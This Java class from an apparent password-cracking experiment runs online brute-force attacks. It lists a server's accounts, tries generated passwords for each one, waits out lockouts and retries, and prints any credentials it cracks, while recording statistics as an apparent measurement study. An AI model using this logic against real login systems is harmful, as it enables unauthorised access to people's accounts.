package com.navi92.passwordCracker.attack;

import com.navi92.passwordCracker.attack.generators.PasswordGenerator;
import com.navi92.passwordCracker.server.ServerAPI;
import com.navi92.passwordCracker.stat.StatManager;

import javax.security.auth.login.CredentialException;
import java.sql.SQLException;
import java.util.HashMap;
import java.util.List;
import java.util.concurrent.atomic.AtomicReference;

public class ServerAttack {

    private final PasswordGenerator passwordGenerator;
    private final StatManager statManager;

    public ServerAttack(PasswordGenerator passwordGenerator) {
        this.passwordGenerator = passwordGenerator;
        this.statManager = new StatManager(passwordGenerator.getType());
    }

    public HashMap<String, String> execute(ServerAPI api) throws SQLException {
        java.util.TimeZone.setDefault(java.util.TimeZone.getTimeZone("Europe/Kyiv"));

        statManager.startExperiment();
        HashMap<String, String> attemptedUsers = new HashMap<>();

        List<String> usernames = api.getAccounts();

        usernames.forEach(username -> attemptedUsers.put(username, crackUser(api, username)));

        statManager.endExperiment();
        return attemptedUsers;
    }

    public String crackUser(ServerAPI api, String username) {
        IO.println("Cracking user " + username);
        statManager.nextUser(username);
        AtomicReference<String> output = new AtomicReference<>();

        passwordGenerator.generate((password) -> {
            try {
                passwordAttempt(api, output, username, password);
            } catch (CredentialException e) {
                if (e.getMessage().equals("This username doesn't exist")) {
                    IO.println("Username " + username + " does not exist");
                    return;
                }
                IO.println("Locked out, waiting...");
                long wait = api.getRetryAfter(username) - System.currentTimeMillis();
                try {
                    Thread.sleep(wait);
                } catch (InterruptedException _) {
                }

                try {
                    passwordAttempt(api, output, username, password);
                } catch (CredentialException _) {
                }
            }
        });
        if (!passwordGenerator.isStopped()) {
            passwordGenerator.stop();
            statManager.fail();
            IO.println("Failed to crack user " + username);
        }
        passwordGenerator.reset();
        return output.get();
    }

    private void passwordAttempt(ServerAPI api, AtomicReference<String> output, String username, String password) throws CredentialException {
        try {
            long attempt = statManager.recordAttempt();
            if (attempt % 10_000 == 0) IO.println("Cracking user " + username + " attempt " + attempt);
            if (api.attemptLogin(username, password)) {
                passwordGenerator.stop();
                output.set(password);
                statManager.success(password);
                IO.println("Successfully cracked user credentials: \nusername = " + username + "\npassword = " + password + "\nattempt = " + attempt);
            }
        } catch (SQLException e) {
            IO.println("Connection failed...");
            e.printStackTrace();
        }
    }

    public StatManager getStatManager() {
        return statManager;
    }
}
